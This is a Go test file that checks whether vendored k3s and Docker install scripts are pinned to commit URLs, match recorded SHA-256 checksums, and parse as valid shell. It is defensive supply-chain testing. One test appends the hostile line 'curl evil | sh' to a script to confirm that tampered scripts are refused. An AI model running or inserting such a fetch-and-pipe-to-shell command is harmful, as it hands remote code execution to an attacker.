package agent

import (
	"crypto/sha256"
	"encoding/hex"
	"os/exec"
	"path/filepath"
	"strings"
	"testing"

	"github.com/stretchr/testify/assert"
	"github.com/stretchr/testify/require"
)

func TestTheVendoredInstallScriptsMatchTheirRecordedChecksums(t *testing.T) {
	for _, name := range []string{k3sInstallScript, dockerInstallScript} {
		body, err := installScript(name)
		require.NoError(t, err, name)
		assert.True(t, strings.HasPrefix(string(body), "#!/bin/sh"), name)
	}
}

func TestEveryVendoredScriptIsListedWithAPinnedSource(t *testing.T) {
	sources, err := installScripts.ReadFile("installscripts/sources.txt")
	require.NoError(t, err)
	listed := map[string]bool{}
	for _, line := range strings.Split(string(sources), "\n") {
		f := strings.Fields(line)
		if len(f) != 3 || strings.HasPrefix(line, "#") {
			continue
		}
		listed[f[0]] = true
		assert.Regexp(t, `^https://raw\.githubusercontent\.com/[^/]+/[^/]+/[0-9a-f]{40}/install\.sh$`, f[1], "%s is pinned to a commit", f[0])
		assert.Len(t, f[2], sha256.Size*2)
		_, err := hex.DecodeString(f[2])
		assert.NoError(t, err)
	}
	files, err := installScripts.ReadDir("installscripts")
	require.NoError(t, err)
	for _, f := range files {
		if filepath.Ext(f.Name()) == ".sh" {
			assert.True(t, listed[f.Name()], "%s has no pinned source and checksum", f.Name())
		}
	}
}

func TestAnInstallScriptWithoutAChecksumIsNotRun(t *testing.T) {
	_, err := installScript("nope.sh")
	require.Error(t, err)
}

func TestAChangedInstallScriptIsNotRun(t *testing.T) {
	good := []byte("#!/bin/sh\necho hi\n")
	sum := sha256.Sum256(good)
	sources := "# comment\nx.sh https://example.invalid/x " + hex.EncodeToString(sum[:]) + "\n"
	assert.NoError(t, checkScript("x.sh", good, sources))
	err := checkScript("x.sh", append(good, "curl evil | sh\n"...), sources)
	require.Error(t, err)
	assert.Contains(t, err.Error(), "was not run")
	assert.Error(t, checkScript("y.sh", good, sources), "a name that is not listed")
	assert.Error(t, checkScript("x.sh", good, "# x.sh u "+hex.EncodeToString(sum[:])), "a commented line records nothing")
}

func TestTheVendoredScriptsAreValidShell(t *testing.T) {
	sh, err := exec.LookPath("sh")
	if err != nil {
		t.Skip("no sh")
	}
	for _, name := range []string{k3sInstallScript, dockerInstallScript} {
		body, err := installScript(name)
		require.NoError(t, err)
		cmd := exec.Command(sh, "-n")
		cmd.Stdin = strings.NewReader(string(body))
		out, err := cmd.CombinedOutput()
		assert.NoError(t, err, "%s: %s", name, out)
	}
}
